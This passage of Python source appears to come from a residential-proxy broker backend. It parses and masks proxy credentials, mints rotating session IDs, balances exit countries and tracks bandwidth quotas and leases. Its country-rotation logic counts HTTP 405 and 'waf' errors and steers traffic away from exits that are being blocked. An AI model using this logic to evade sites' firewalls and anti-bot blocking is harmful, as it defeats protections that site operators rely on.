    ws_tickets: dict[str, tuple[float, str, str, str]] = {}
    ws_ip_counts: dict[str, int] = defaultdict(int)
    revoked_ui_tokens: dict[str, float] = {}
    token_hash_cache: dict[str, str] = {}
    live_nodes: dict[str, dict] = {}
    gw_exec_ref: list[ThreadPoolExecutor | None] = [None]
    job_start_cache: dict[str, float] = {}
    lookup_sem = asyncio.Semaphore(24)
    collector_tier_cache: dict[tuple[str, int, int], dict[str, list[str]]] = {}
    bcast_state: dict[str, object] = {"last_t": 0.0, "timer": None, "last_inputs": {}}

    def _load_or_create_ui_secret() -> bytes:
        os.makedirs(base_data, exist_ok=True)
        sec_path = os.path.join(base_data, ".ui_secret")
        if os.path.isfile(sec_path):
            with contextlib.suppress(OSError):
                raw_s = open(sec_path, "rb").read(128)
                if len(raw_s) >= 16:
                    return raw_s[:64]
        new_sec = secrets.token_bytes(32)
        tmp_s = f"{sec_path}.tmp.{secrets.token_hex(4)}"
        with open(tmp_s, "wb") as sf:
            sf.write(new_sec)
        if os.name != "nt":
            with contextlib.suppress(OSError):
                os.chmod(tmp_s, 0o600)
        os.replace(tmp_s, sec_path)
        return new_sec

    _ui_secret_bytes = _load_or_create_ui_secret()
    _ui_sign_key = hashlib.sha256(b"ufasproxy-ui-v2\0" + _ui_secret_bytes).digest()
    ssh_tasks: set[asyncio.Task[None]] = set()
    prov_jobs: dict[str, dict] = {}
    job_locks: dict[str, asyncio.Lock] = {}
    bank_locks: dict[str, asyncio.Lock] = {}
    in_flight_withdraw: dict[str, set[str]] = {}
    pending_file_rpcs: dict[str, tuple[str, asyncio.Future]] = {}
    pending_cmd_acks: dict[str, tuple[str, asyncio.Event]] = {}
    _broker_leases_path = os.path.join(base_data, "broker_leases.json")
    _hybrid_cfg_path = os.path.join(base_data, "hybrid_proxy.json")
    _hybrid_rr = [0]

    _VALID_PROXY_PROTOCOLS = ("auto", "socks5", "http", "https")
    _SESSION_PLACEHOLDER_RE = re.compile(r"(?:\{(?:rand|random|sid|session)\}|<(?:sid|session)>|\[(?:rand|session)\])", re.I)
    _STICKY_SUFFIX_RE = re.compile(r"((?:^|[-_])(?:session|sessid|sid)[-_])[a-z0-9]+(?=$|[-_])", re.I)

    def _parse_hybrid_proxy_line(raw: str, default_scheme: str = "http") -> str:
        s = (raw or "").strip().strip('"').strip("'")
        if not s or s.startswith("#"):
            return ""
        s = re.split(r"\s+#", s, maxsplit=1)[0].strip()
        if not s:
            return ""
        scheme_s = default_scheme if default_scheme in ("http", "https", "socks5", "socks5h") else "http"
        if "://" in s:
            try:
                u = urlparse(s)
                if u.scheme.lower() in ("http", "https", "socks5", "socks5h") and u.hostname and (u.port is None or 1 <= u.port <= 65535):
                    return s
            except Exception:
                return ""
            return ""
        if "\t" in s:
            s = s.replace("\t", ":")
        if ":" not in s and "," in s:
            s = s.replace(",", ":")
        low_s = s.lower()
        for pref in ("socks5h:", "socks5:", "https:", "http:"):
            if low_s.startswith(pref):
                scheme_s = pref[:-1]
                s = s[len(pref):].strip()
                break
        if "@" in s and not s.startswith("["):
            creds, hostpart = s.rsplit("@", 1)
            hp = hostpart.split("/", 1)[0].rsplit(":", 1)
            if len(hp) == 2 and hp[1].isdigit():
                host, port = hp[0].strip(), int(hp[1])
                up = creds.split(":", 1)
                usr, pwd = up[0].strip(), (up[1].strip() if len(up) > 1 else "")
                if host and 1 <= port <= 65535:
                    if usr or pwd:
                        return f"{scheme_s}://{quote(usr, safe='{}')}:{quote(pwd, safe='{}')}@{host}:{port}"
                    return f"{scheme_s}://{host}:{port}"
            return ""
        parts = s.split(":", 3)
        if len(parts) == 4:
            p0, p1, p2, p3 = (x.strip() for x in parts)
            port1 = int(p1) if p1.isdigit() and 1 <= int(p1) <= 65535 else 0
            port3 = int(p3) if p3.isdigit() and 1 <= int(p3) <= 65535 else 0
            h0_like = bool(p0 and ("." in p0 or ":" in p0 or p0.lower() == "localhost"))
            h2_like = bool(p2 and ("." in p2 or ":" in p2 or p2.lower() == "localhost"))
            if port3 and p2 and (not port1 or not p0 or (h2_like and not h0_like)):
                return f"{scheme_s}://{quote(p0, safe='{}')}:{quote(p1, safe='{}')}@{p2}:{port3}"
            if port1 and p0:
                return f"{scheme_s}://{quote(p2, safe='{}')}:{quote(p3, safe='{}')}@{p0}:{port1}"
            if port3 and p2:
                return f"{scheme_s}://{quote(p0, safe='{}')}:{quote(p1, safe='{}')}@{p2}:{port3}"
        if len(parts) == 2 and parts[1].isdigit():
            host, port = parts[0].strip(), int(parts[1])
            if host and 1 <= port <= 65535:
                return f"{scheme_s}://{host}:{port}"
        return ""

    def _mask_hybrid_proxy(u: str) -> str:
        try:
            p = urlparse(u)
            if p.username and p.password:
                return f"{p.scheme}://{p.username}:***@{p.hostname}:{p.port}"
            if p.hostname and p.port:
                return f"{p.scheme}://{p.hostname}:{p.port}"
        except Exception:
            pass
        return "<redacted-proxy>"

    _proxyrack_cc_rr = [0]
    _proxyrack_sea_ccs = ("SG", "ID", "MY")
    _tprx_primary_ccs = ("sg", "id", "my")
    _tprx_fallback_ccs = ("th", "vn", "ph")
    _tprx_cc_rr = [0]
    _tprx_cc_stats: dict[str, dict[str, object]] = {}
    _hybrid_mint_lock = __import__("threading").Lock()
    _TPRX_WINDOW_S = 300.0
    _TPRX_HIGH_ROT_THRESH = 5
    _HYB_BW_WINDOW_S = 30.0
    _hybrid_bw_samples: deque[tuple[float, int, int]] = deque()
    _bw_alert_state: dict[str, float] = {"last_ts": 0.0}

    def _is_lookup_capable_proxy(u: str) -> bool:
        try:
            p = urlparse(u)
            scheme = (p.scheme or "http").lower()
            host = (p.hostname or "").lower()
        except Exception:
            return False
        if scheme not in ("http", "https", "socks5", "socks5h"):
            return False
        if not host or "dataimpulse" in host:
            return False
        return True

    def _extract_proxy_country(proxy_url: str) -> tuple[bool, str]:
        try:
            p = urlparse(proxy_url)
            host = (p.hostname or "").lower()
            is_tprx = ("tprx." in host) or ("trueproxies" in host)
            if not is_tprx:
                return False, ""
            m = re.search(r"-country-([a-z0-9]+)", p.username or "", flags=re.I)
            return True, (m.group(1).lower() if m else "global")
        except Exception:
            return False, ""

    def _prune_tprx_events_locked(ent: dict[str, object], cutoff: float) -> int:
        evs: deque = ent["events"]  # type: ignore[assignment]
        while evs and evs[0][0] < cutoff:
            evs.popleft()
        return sum(w for _, w in evs)

    def _record_tprx_rotation(proxy_url: str, *, reason: str = "", error: str = "", status_code: object = None) -> None:
        is_tprx, cc = _extract_proxy_country(proxy_url)
        if not is_tprx or not cc:
            return
        r_low = reason.lower()
        e_low = error.lower()
        is_405 = (
            status_code == 405
            or str(status_code or "") == "405"
            or "405" in r_low
            or "405" in e_low
            or "waf" in r_low
            or "waf" in e_low
        )
        now_m = time.monotonic()
        cutoff = now_m - _TPRX_WINDOW_S
        with _hybrid_mint_lock:
            ent = _tprx_cc_stats.setdefault(cc, {"mints": 0, "rotations": 0, "errors_405": 0, "events": deque()})
            ent["rotations"] = int(ent["rotations"]) + 1
            if is_405:
                ent["errors_405"] = int(ent["errors_405"]) + 1
            _prune_tprx_events_locked(ent, cutoff)
            ent["events"].append((now_m, 2 if is_405 else 1))  # type: ignore[attr-defined]

    def _pick_tprx_country_locked() -> str:
        cutoff = time.monotonic() - _TPRX_WINDOW_S
        pens: dict[str, int] = {}
        for cc in _tprx_primary_ccs + _tprx_fallback_ccs:
            ent = _tprx_cc_stats.get(cc)
            pens[cc] = _prune_tprx_events_locked(ent, cutoff) if ent else 0
        if all(pens[c] >= _TPRX_HIGH_ROT_THRESH for c in _tprx_primary_ccs):
            candidates = _tprx_primary_ccs + _tprx_fallback_ccs
        else:
            candidates = _tprx_primary_ccs
        min_p = min(pens[c] for c in candidates)
        best = [c for c in candidates if pens[c] == min_p]
        idx = _tprx_cc_rr[0] % len(best)
        _tprx_cc_rr[0] += 1
        return best[idx]

    def _tprx_country_stats_snapshot() -> dict[str, dict[str, int]]:
        cutoff = time.monotonic() - _TPRX_WINDOW_S
        with _hybrid_mint_lock:
            snap: dict[str, dict[str, int]] = {}
            for cc, ent in sorted(_tprx_cc_stats.items()):
                pen = _prune_tprx_events_locked(ent, cutoff)
                snap[cc] = {
                    "mints": int(ent["mints"]),
                    "rotations": int(ent["rotations"]),
                    "errors_405": int(ent["errors_405"]),
                    "recent_penalty": pen,
                }
            return snap

    def _mint_hybrid_slot_proxy(
        proxies: list[str],
        slot_idx: int = 0,
        *,
        region_mode: str | None = None,
        protocol: str | None = None,
        track_stats: bool = True,
        avoid: str = "",
    ) -> str:
        if not proxies:
            return ""
        eff_region = str(region_mode or hybrid_cfg.get("region_mode") or "all").strip().lower()
        if eff_region not in ("all", "sea"):
            eff_region = "all"
        eff_proto = str(protocol or hybrid_cfg.get("protocol") or "socks5").strip().lower()
        if eff_proto not in _VALID_PROXY_PROTOCOLS:
            eff_proto = "socks5"
        def _proxy_hp(raw_u: str) -> tuple[str, int]:
            try:
                pu = urlparse(raw_u)
                sc = (pu.scheme or "http").lower()
                pt = pu.port or (1080 if sc in ("socks5", "socks5h") else (8443 if sc == "https" else 8080))
                return ((pu.hostname or "").lower(), int(pt))
            except Exception:
                return ("", 0)

        avoid_hp = _proxy_hp(avoid) if avoid else ("", 0)
        with _hybrid_mint_lock:
            n_p = len(proxies)
            idx = _hybrid_rr[0] % n_p
            if avoid and n_p > 1:
                cand = proxies[idx]
                if cand == avoid or (avoid_hp[0] and _proxy_hp(cand) == avoid_hp):
                    idx = (idx + 1) % n_p
            _hybrid_rr[0] = (idx + 1) % max(1, n_p)
        base = proxies[idx]
        try:
            p = urlparse(base)
            host = (p.hostname or "").lower()
            usr = unquote(p.username) if p.username is not None else ""
            pwd = unquote(p.password) if p.password is not None else ""
            if usr and pwd and ("dataimpulse" in host or "__" in usr):
                clean_u = re.sub(r"(?:__s|;sessid)\.[a-z0-9]+", "", usr, flags=re.I)
                sid = secrets.token_hex(4)
                scheme = (p.scheme or "http").lower()
                port = p.port or (1080 if scheme in ("socks5", "socks5h") else 8080)
                h_fmt = f"[{p.hostname}]" if (p.hostname and ":" in p.hostname) else p.hostname
                return f"{scheme}://{quote(clean_u, safe=';')};sessid.{sid}:{quote(pwd, safe='')}@{h_fmt}:{port}"
            is_tprx = ("tprx." in host) or ("trueproxies" in host)
            if usr and pwd and ("proxyrack" in host or is_tprx):
                clean_u = re.sub(r"(?:-rotate(?=-|$)|-session-[a-z0-9]+)", "", usr, flags=re.I)
                m_cc = re.search(r"-country-([a-z0-9]+)", clean_u, flags=re.I)
                m_city = re.search(r"-city-([a-z0-9_]+)", clean_u, flags=re.I)
                with _hybrid_mint_lock:
                    if is_tprx:
                        if m_cc:
                            cc_l = m_cc.group(1).lower()
                        elif m_city:
                            cc_l = "global"
                        elif eff_region == "sea":
                            cc_l = _pick_tprx_country_locked()
                            clean_u = f"{clean_u}-country-{cc_l}"
                        else:
                            cc_l = "global"
                        if track_stats:
                            ent = _tprx_cc_stats.setdefault(cc_l, {"mints": 0, "rotations": 0, "errors_405": 0, "events": deque()})
                            ent["mints"] = int(ent["mints"]) + 1
                    elif not m_cc:
                        cc = _proxyrack_sea_ccs[_proxyrack_cc_rr[0] % len(_proxyrack_sea_ccs)]
                        _proxyrack_cc_rr[0] += 1
                        clean_u = f"{clean_u}-country-{cc}"
                scheme = (p.scheme or "http").lower()
                port = p.port
                if is_tprx and eff_proto != "auto":
                    if eff_proto == "socks5":
                        scheme = "socks5"
                        if port in (8080, 8443):
                            port = 1080
                    elif eff_proto == "https":
                        scheme = "https"
                        if port in (1080, 8080):
                            port = 8443
                    elif eff_proto == "http":
                        scheme = "http"
                        if port in (1080, 8443):
                            port = 8080
                if port is None:
                    port = 1080 if scheme in ("socks5", "socks5h") else (8443 if scheme == "https" else 8080)
                sid = secrets.token_hex(4)
                return f"{scheme}://{quote(clean_u, safe='')}-session-{sid}:{quote(pwd, safe='')}@{p.hostname}:{port}"
            # Generic / global proxy: fill {rand}/{sid}/{session} placeholders or refresh explicit -session-<id> suffixes
            sid = secrets.token_hex(4)
            new_u = _SESSION_PLACEHOLDER_RE.sub(sid, usr) if usr else ""
            new_p = _SESSION_PLACEHOLDER_RE.sub(sid, pwd) if pwd else ""
            if new_u and new_u == usr and _STICKY_SUFFIX_RE.search(new_u):
                new_u = _STICKY_SUFFIX_RE.sub(rf"\g<1>{sid}", new_u, count=1)
            if (new_u != usr) or (new_p != pwd):
                scheme = (p.scheme or "http").lower()
                port = p.port or (1080 if scheme in ("socks5", "socks5h") else (8443 if scheme == "https" else 8080))
                h_fmt = f"[{p.hostname}]" if (p.hostname and ":" in p.hostname) else p.hostname
                if new_u or new_p:
                    return f"{scheme}://{quote(new_u, safe='')}:{quote(new_p, safe='')}@{h_fmt}:{port}"
                return f"{scheme}://{h_fmt}:{port}"
        except Exception:
            pass
        return base

    def _load_hybrid_cfg() -> dict:
        default = {
            "enabled": False,
            "proxies": [],
            "max_vpn_slots": 0,
            "per_node_vpn_pct": 0,
            "quota_limit_gb": 0.0,
            "plan_limit_mbps": 0.0,
            "proxy_only_vps": [],
            "api_token": "",
            "region_mode": "all",
            "protocol": "socks5",
            "used_bytes_tx": 0,
            "used_bytes_rx": 0,
            "reset_at": 0.0,
            "per_vps_bytes": {},
            "alert_80_sent": False,
            "alert_100_sent": False,
        }
        if not os.path.isfile(_hybrid_cfg_path):
            return default
        try:
            raw = json.loads(open(_hybrid_cfg_path, "r", encoding="utf-8").read())
            if not isinstance(raw, dict):
                return default
            out = dict(default)
            out["enabled"] = bool(raw.get("enabled", False))
            out["proxies"] = [x for x in (raw.get("proxies") or []) if isinstance(x, str) and x.strip()]
            out["max_vpn_slots"] = max(-1, min(1000, int(raw.get("max_vpn_slots") if raw.get("max_vpn_slots") is not None else 0)))
            out["per_node_vpn_pct"] = max(0, min(100, int(raw.get("per_node_vpn_pct") or 0)))
            out["quota_limit_gb"] = max(0.0, float(raw.get("quota_limit_gb") or 0.0))
            out["plan_limit_mbps"] = max(0.0, float(raw.get("plan_limit_mbps") or 0.0))
            out["proxy_only_vps"] = [str(x).strip() for x in (raw.get("proxy_only_vps") or []) if isinstance(x, str) and x.strip()]
            out["api_token"] = str(raw.get("api_token") or "").strip()
            rm = str(raw.get("region_mode") or "all").strip().lower()
            out["region_mode"] = rm if rm in ("all", "sea") else "all"
            pr = str(raw.get("protocol") or "socks5").strip().lower()
            out["protocol"] = pr if pr in _VALID_PROXY_PROTOCOLS else "socks5"
            out["used_bytes_tx"] = max(0, int(raw.get("used_bytes_tx") or 0))
            out["used_bytes_rx"] = max(0, int(raw.get("used_bytes_rx") or 0))
            out["reset_at"] = float(raw.get("reset_at") or 0.0)
            pvb = raw.get("per_vps_bytes")
            out["per_vps_bytes"] = {str(k): max(0, int(v or 0)) for k, v in pvb.items()} if isinstance(pvb, dict) else {}
            out["alert_80_sent"] = bool(raw.get("alert_80_sent", False))
            out["alert_100_sent"] = bool(raw.get("alert_100_sent", False))
            return out
        except Exception:
            return default

    hybrid_cfg: dict = _load_hybrid_cfg()
    _hybrid_save_state: dict[str, object] = {"dirty": False, "last_ts": 0.0, "timer": None}
    _broker_save_state: dict[str, object] = {"dirty": False, "last_ts": 0.0, "timer": None}

    def _write_json_atomic(dst_path: str, data_obj: dict) -> None:
        with contextlib.suppress(OSError):
            os.makedirs(base_data, exist_ok=True)
            tmp_p = f"{dst_path}.tmp.{secrets.token_hex(4)}"
            with open(tmp_p, "w", encoding="utf-8") as fh:
                json.dump(data_obj, fh, separators=(",", ":"))
            if os.name != "nt":
                with contextlib.suppress(OSError):
                    os.chmod(tmp_p, 0o600)
            os.replace(tmp_p, dst_path)

    def _schedule_debounced_json_flush() -> None:
        if app_closing[0]:
            return
        with contextlib.suppress(RuntimeError):
            loop = asyncio.get_running_loop()
            if _hybrid_save_state.get("timer") is None and _broker_save_state.get("timer") is None:
                def _trigger_flush() -> None:
                    _hybrid_save_state["timer"] = None
                    _broker_save_state["timer"] = None
                    if not app_closing[0]:
                        asyncio.create_task(_flush_debounced_json_files())

                h = loop.call_later(5.0, _trigger_flush)
                _hybrid_save_state["timer"] = h
                _broker_save_state["timer"] = h

    async def _flush_debounced_json_files() -> None:
        async with broker_lock:
            if _hybrid_save_state.get("dirty"):
                _save_hybrid_cfg_locked(force=True)
            if _broker_save_state.get("dirty"):
                _save_broker_leases_locked(force=True)

    def _save_hybrid_cfg_locked(*, force: bool = False) -> None:
        now_m = time.monotonic()
        last_ts = float(_hybrid_save_state.get("last_ts") or 0.0)
        if not force and last_ts > 0.0 and (now_m - last_ts) < 5.0:
            _hybrid_save_state["dirty"] = True
            _schedule_debounced_json_flush()
            return
        _hybrid_save_state["dirty"] = False
        _hybrid_save_state["last_ts"] = now_m
        _write_json_atomic(_hybrid_cfg_path, hybrid_cfg)

    def _lease_vpn_count(rec: dict) -> int:
        if rec.get("mode") == "dataimpulse":
            return 0
        if rec.get("vpn_count") is not None:
            return max(0, int(rec["vpn_count"]))
        return max(0, int(rec.get("count") or 0))

    def _lease_di_count(rec: dict) -> int:
        mode = str(rec.get("mode") or "vpn")
        if mode == "dataimpulse":
            return max(0, int(rec.get("count") or 0))
        if mode == "hybrid":
            di_s = rec.get("di_slots")
            if isinstance(di_s, list):
                return len(di_s)
            return max(0, int(rec.get("count") or 0) - _lease_vpn_count(rec))
        return 0

    def _compute_hybrid_bw_locked(now_w: float) -> tuple[float, float, float, float]:
        cutoff = now_w - _HYB_BW_WINDOW_S
        while _hybrid_bw_samples and _hybrid_bw_samples[0][0] < cutoff:
            _hybrid_bw_samples.popleft()
        sum_tx = sum(s[1] for s in _hybrid_bw_samples)
        sum_rx = sum(s[2] for s in _hybrid_bw_samples)
        scale = 8.0 / (_HYB_BW_WINDOW_S * 1_000_000.0)
        tx_mbps = round(sum_tx * scale, 3)
        rx_mbps = round(sum_rx * scale, 3)
        tot_mbps = round((sum_tx + sum_rx) * scale, 3)
        plan_lim = float(hybrid_cfg.get("plan_limit_mbps") or 0.0)
        bw_pct = round((tot_mbps / plan_lim) * 100.0, 1) if plan_lim > 0 else 0.0
        return tx_mbps, rx_mbps, tot_mbps, bw_pct

    def _apply_hybrid_traffic_bytes_locked(vps_id: str, d_tx: int, d_rx: int) -> list[str]:
        if d_tx <= 0 and d_rx <= 0:
            return []
        now_w = time.time()
        hybrid_cfg["used_bytes_tx"] = int(hybrid_cfg.get("used_bytes_tx") or 0) + d_tx
        hybrid_cfg["used_bytes_rx"] = int(hybrid_cfg.get("used_bytes_rx") or 0) + d_rx
        if vps_id:
            pvb = hybrid_cfg.setdefault("per_vps_bytes", {})
            pvb[vps_id] = int(pvb.get(vps_id) or 0) + d_tx + d_rx
        _hybrid_bw_samples.append((now_w, d_tx, d_rx))
        tx_mbps, rx_mbps, tot_mbps, bw_pct = _compute_hybrid_bw_locked(now_w)
        alerts: list[str] = []
        lim_gb = float(hybrid_cfg.get("quota_limit_gb") or 0.0)
        if lim_gb > 0:
            lim_b = int(lim_gb * 1_000_000_000)
            tot_b = int(hybrid_cfg.get("used_bytes_tx") or 0) + int(hybrid_cfg.get("used_bytes_rx") or 0)
            used_gb = tot_b / 1_000_000_000.0
            pct = (tot_b / lim_b) * 100.0 if lim_b > 0 else 0.0
            vps_lbl = html.escape(vps_id or "unknown")
            if tot_b >= lim_b and not hybrid_cfg.get("alert_100_sent"):
                hybrid_cfg["alert_100_sent"] = True
                hybrid_cfg["alert_80_sent"] = True
                alerts.append(
                    f"<b>HYBRID QUOTA 100% REACHED</b>\n"
                    f"Usage: <code>{used_gb:.3f} / {lim_gb:.3f} GB</code> ({pct:.1f}%)\n"
                    f"Last VPS: <code>{vps_lbl}</code> — DataImpulse overflow paused."
                )
            elif tot_b >= int(lim_b * 0.8) and not hybrid_cfg.get("alert_80_sent"):
                hybrid_cfg["alert_80_sent"] = True
                alerts.append(
                    f"<b>HYBRID QUOTA WARNING (80%)</b>\n"
                    f"Usage: <code>{used_gb:.3f} / {lim_gb:.3f} GB</code> ({pct:.1f}%)\n"
                    f"Last VPS: <code>{vps_lbl}</code>"
                )
        plan_lim = float(hybrid_cfg.get("plan_limit_mbps") or 0.0)
        if plan_lim > 0 and tot_mbps >= plan_lim * 0.9 and (now_w - float(_bw_alert_state.get("last_ts") or 0.0)) >= 300.0:
            _bw_alert_state["last_ts"] = now_w
            alerts.append(
                f"<b>HYBRID BANDWIDTH WARNING ({bw_pct:.1f}%)</b>\n"
                f"Live: <code>{tot_mbps:.2f} / {plan_lim:.2f} Mbps</code> "
                f"(TX {tx_mbps:.2f}, RX {rx_mbps:.2f})"
            )
        _save_hybrid_cfg_locked()
        return alerts

    def _record_hybrid_traffic_locked(vps_id: str, delta: object) -> bool:
        if not isinstance(delta, dict):
            return False
        try:
            d_tx = max(0, min(10_000_000_000, int(delta.get("tx") or 0)))
            d_rx = max(0, min(10_000_000_000, int(delta.get("rx") or 0)))
        except (TypeError, ValueError):
            return False
        if d_tx <= 0 and d_rx <= 0:
            return False
        _apply_hybrid_traffic_bytes_locked(vps_id, d_tx, d_rx)
        return True

    def _record_lease_traffic_locked(lid: str, vps_id: str, body: dict, *, rec: dict | None = None) -> list[str]:
        if not isinstance(body, dict):
            return []
        tot_obj = body.get("traffic_total")
        closed_ent = _recent_closed_leases.get(lid) if rec is None else None
        if closed_ent is not None and closed_ent[3] and vps_id and closed_ent[3] != vps_id:
            closed_ent = None
        is_own_proxy = bool(rec.get("own_proxy")) if rec is not None else (
            lid.startswith("di_vip_") or bool(closed_ent is not None and len(closed_ent) >= 5 and closed_ent[4])
        )
        if isinstance(tot_obj, dict) and (rec is not None or closed_ent is not None):
            try:
                tot_tx = max(0, min(10_000_000_000_000, int(tot_obj.get("tx") or 0)))
                tot_rx = max(0, min(10_000_000_000_000, int(tot_obj.get("rx") or 0)))
            except (TypeError, ValueError):
                return []
            if rec is not None:
                last_tx = max(0, int(rec.get("last_tx") or 0))
                last_rx = max(0, int(rec.get("last_rx") or 0))
                d_tx = max(0, tot_tx - last_tx)
                d_rx = max(0, tot_rx - last_rx)
                rec["last_tx"] = max(last_tx, tot_tx)
                rec["last_rx"] = max(last_rx, tot_rx)
            else:
                assert closed_ent is not None
                last_tx, last_rx, _, c_vid = closed_ent[:4]
                d_tx = max(0, tot_tx - last_tx)
                d_rx = max(0, tot_rx - last_rx)
                _recent_closed_leases[lid] = (max(last_tx, tot_tx), max(last_rx, tot_rx), time.time(), c_vid or vps_id, is_own_proxy)
            if is_own_proxy:
                return []
            return _apply_hybrid_traffic_bytes_locked(vps_id, d_tx, d_rx)
        delta_obj = body.get("traffic_delta")
        if not isinstance(delta_obj, dict):
            return []
        if rec is None and closed_ent is None and not lid.startswith("di_"):
            return []
        try:
            d_tx = max(0, min(10_000_000_000, int(delta_obj.get("tx") or 0)))
            d_rx = max(0, min(10_000_000_000, int(delta_obj.get("rx") or 0)))
        except (TypeError, ValueError):
            return []
        if d_tx <= 0 and d_rx <= 0:
            return []
        if rec is not None:
            rec["last_tx"] = max(0, int(rec.get("last_tx") or 0)) + d_tx
            rec["last_rx"] = max(0, int(rec.get("last_rx") or 0)) + d_rx
        elif closed_ent is not None:
            last_tx, last_rx, _, c_vid = closed_ent[:4]
            _recent_closed_leases[lid] = (last_tx + d_tx, last_rx + d_rx, time.time(), c_vid or vps_id, is_own_proxy)
        if is_own_proxy:
            return []
        return _apply_hybrid_traffic_bytes_locked(vps_id, d_tx, d_rx)

    def _hybrid_quota_exceeded_locked() -> bool:
        lim_gb = float(hybrid_cfg.get("quota_limit_gb") or 0.0)
        if lim_gb <= 0:
            return False
        tot_b = int(hybrid_cfg.get("used_bytes_tx") or 0) + int(hybrid_cfg.get("used_bytes_rx") or 0)
        return tot_b >= int(lim_gb * 1_000_000_000)

    def _hybrid_public_view_locked() -> dict:
        now_w = time.time()
        h_leases = [
            v for v in active_broker_leases.values()
            if v.get("mode") in ("dataimpulse", "hybrid")
            and float(v.get("expires_at") or 0.0) > now_w
            and not v.get("own_proxy")
        ]
        tx_b = int(hybrid_cfg.get("used_bytes_tx") or 0)
        rx_b = int(hybrid_cfg.get("used_bytes_rx") or 0)
        tx_mbps, rx_mbps, total_mbps, bw_pct = _compute_hybrid_bw_locked(now_w)
        return {
            "enabled": bool(hybrid_cfg.get("enabled")),
            "proxy_count": len(hybrid_cfg.get("proxies") or []),
            "proxies_masked": [_mask_hybrid_proxy(u) for u in (hybrid_cfg.get("proxies") or [])[:20]],
            "max_vpn_slots": int(hybrid_cfg.get("max_vpn_slots") or 0),
            "per_node_vpn_pct": int(hybrid_cfg.get("per_node_vpn_pct") or 0),
            "quota_limit_gb": float(hybrid_cfg.get("quota_limit_gb") or 0.0),
            "plan_limit_mbps": float(hybrid_cfg.get("plan_limit_mbps") or 0.0),
            "region_mode": str(hybrid_cfg.get("region_mode") or "all"),
            "protocol": str(hybrid_cfg.get("protocol") or "socks5"),
            "tx_mbps": tx_mbps,
            "rx_mbps": rx_mbps,
            "total_mbps": total_mbps,
            "bw_pct": bw_pct,
            "country_stats": _tprx_country_stats_snapshot(),
            "proxy_only_vps": list(hybrid_cfg.get("proxy_only_vps") or []),
            "api_token_set": bool(hybrid_cfg.get("api_token")),
            "used_bytes_tx": tx_b,
            "used_bytes_rx": rx_b,
            "used_bytes_total": tx_b + rx_b,
            "quota_exceeded": _hybrid_quota_exceeded_locked(),
            "active_hybrid_leases": len(h_leases),
            "active_hybrid_slots": sum(_lease_di_count(v) for v in h_leases),
            "reset_at": float(hybrid_cfg.get("reset_at") or 0.0),
            "per_vps_bytes": dict(hybrid_cfg.get("per_vps_bytes") or {}),
        }

    def _load_broker_leases() -> dict[str, dict]:
        if not os.path.isfile(_broker_leases_path):
            return {}
        try:
            with open(_broker_leases_path, "r", encoding="utf-8") as fh:
                raw = json.load(fh)
        except Exception:
            return {}
        if not isinstance(raw, dict):
            return {}
        now_w = time.time()
        loaded: dict[str, dict] = {}
        for lid, rec in raw.items():
            if not isinstance(lid, str) or not isinstance(rec, dict):
                continue
            exp_at = float(rec.get("expires_at") or 0.0)
            if exp_at <= now_w:
                continue
            own = str(rec.get("owner") or "").strip()
            vid = str(rec.get("vps_id") or "").strip()
            if own and vid:
                item = {
                    "owner": own,
                    "vps_id": vid,
                    "count": int(rec.get("count") or 0),
                    "expires_at": exp_at,
                    "created_at": float(rec.get("created_at") or 0.0),
                    "gw_url": str(rec.get("gw_url") or "").strip().rstrip("/"),
                }
                if rec.get("mode"):
                    item["mode"] = str(rec.get("mode"))
                if rec.get("own_proxy") or lid.startswith("di_vip_"):
                    item["own_proxy"] = True
                if rec.get("vpn_count") is not None:
                    item["vpn_count"] = max(0, int(rec.get("vpn_count") or 0))
                if isinstance(rec.get("di_slots"), list):
                    item["di_slots"] = [str(x) for x in rec["di_slots"] if isinstance(x, str)]
                if isinstance(rec.get("slots"), list):
                    item["slots"] = [str(x) for x in rec["slots"] if isinstance(x, str)]
                if rec.get("last_tx") is not None:
                    item["last_tx"] = max(0, int(rec.get("last_tx") or 0))
                if rec.get("last_rx") is not None:
                    item["last_rx"] = max(0, int(rec.get("last_rx") or 0))
                loaded[lid] = item
        return loaded

    def _save_broker_leases_locked(*, force: bool = False) -> None:
        now_m = time.monotonic()
        last_ts = float(_broker_save_state.get("last_ts") or 0.0)
        if not force and last_ts > 0.0 and (now_m - last_ts) < 5.0:
            _broker_save_state["dirty"] = True
            _schedule_debounced_json_flush()
            return
        _broker_save_state["dirty"] = False
        _broker_save_state["last_ts"] = now_m
        _write_json_atomic(_broker_leases_path, active_broker_leases)

    active_broker_leases: dict[str, dict] = _load_broker_leases()
    _recent_closed_leases: dict[str, tuple[int, int, float, str, bool]] = {}
    pending_broker_slots: dict[str, int] = {}
    pending_vpn_slots: list[int] = [0]
    _gw_cap_cache: dict[str, float] = {"max_slots": 0.0, "active_slots": 0.0, "updated_at": 0.0}
    _vpn_free_since: dict[str, float] = {"since": 0.0, "free_slots": 0.0, "last_promote_ts": 0.0}
    broker_lock = asyncio.Lock()
    broker_reconcile_lock = asyncio.Lock()
    broker_reconcile_state: dict[str, float] = {"last_t": 0.0}

    def _pop_broker_lease_locked(lid: str) -> dict | None:
        rec = active_broker_leases.pop(lid, None)
        if rec is not None and (rec.get("mode") in ("dataimpulse", "hybrid") or lid.startswith("di_")):
            now_c = time.time()
            _recent_closed_leases[lid] = (
                max(0, int(rec.get("last_tx") or 0)),
                max(0, int(rec.get("last_rx") or 0)),
                now_c,
                str(rec.get("vps_id") or ""),
                bool(rec.get("own_proxy")),
            )
            if len(_recent_closed_leases) > 256:
                cutoff = now_c - 600.0
                for k in [k for k, v in _recent_closed_leases.items() if v[2] < cutoff]:
                    _recent_closed_leases.pop(k, None)
                while len(_recent_closed_leases) > 256:
                    _recent_closed_leases.pop(next(iter(_recent_closed_leases)), None)
        return rec
    _PROVIDER_NAME_PAT = re.compile(r"^[a-z0-9][a-z0-9_-]{0,31}$")
    _vpn_expiry_path = os.path.join(base_data, "vpn_expiry.json")

    def _load_vpn_expiry() -> dict[str, float]:
        if not os.path.isfile(_vpn_expiry_path):
            return {}
        try:
            with open(_vpn_expiry_path, "r", encoding="utf-8") as fh:
                raw = json.load(fh)
        except Exception:
            return {}
        if not isinstance(raw, dict):
            return {}
        out: dict[str, float] = {}
        for k, v in raw.items():
            pk = str(k or "").strip().lower()
            if not _PROVIDER_NAME_PAT.match(pk):
                continue
            try:
                fv = float(v)
            except (TypeError, ValueError):
                continue
            if fv > 0:
                out[pk] = round(fv, 1)
        return out

    def _save_vpn_expiry_locked() -> None:
        with contextlib.suppress(OSError):
            os.makedirs(base_data, exist_ok=True)
            tmp_p = f"{_vpn_expiry_path}.tmp.{secrets.token_hex(4)}"
